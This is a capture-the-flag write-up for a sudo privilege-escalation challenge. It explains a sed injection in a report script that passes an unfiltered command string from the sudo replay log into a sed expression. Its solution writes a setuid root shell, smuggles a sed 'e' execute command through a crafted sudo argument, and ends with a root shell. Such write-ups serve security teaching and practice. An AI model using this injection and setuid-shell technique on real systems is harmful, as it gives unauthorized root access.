**Level**: Hard
**Sudo Rule**: `localuser17    ALL=(ALL) NOPASSWD: /bin/ls /reports/, /bin/cat, /usr/local/bin/sudo_report.sh`

**Notes**: This script is vulnerable to a sed statement injection because of the [following lines](https://github.com/networkninja/CTF2022/blob/main/files/challenge_17/sudo_report.sh#L33-L35):

```
    	/usr/bin/sudoreplay -R -s 999 $2 | \
   		 /bin/sed -e 's,\x1B\[[0-9;]*[a-zA-Z],,g' \
   		 -e "s:Replaying sudo session\: ${COMMAND}::" > $TEMP
```

The COMMAND is unfiltered and captured [here](https://github.com/networkninja/CTF2022/blob/main/files/challenge_17/sudo_report.sh#L19-L21) by parsing this out of the replay file:

```
    	COMMAND=$(/usr/bin/sudoreplay -l |\
   	 /bin/grep TSID=${2} |\
   	 /usr/bin/awk -F= '{print $6}')
```

Because we control what COMMAND matches, we can insert any sed replacement commands, including ones that use the execute feature.

Solution:
```
sudo -l
cat /usr/local/bin/sudo_report.sh

cat > /tmp/root.c << EOF
#include <stdlib.h>
main() {
    setuid(0);
    setgid(0);
    system("/bin/bash");
}
EOF

gcc -o /tmp/root /tmp/root.c

cat > /tmp/script.sh << EOF
#!/bin/sh
chown root /tmp/root
chmod 6755 /tmp/root
EOF

chmod +x /tmp/script.sh
sudo cat "::; s:.:/tmp/script.sh :e; s:asdf"
sudo /usr/local/bin/sudo_report.sh list
sudo /usr/local/bin/sudo_report.sh report TSID
/tmp/root
id

```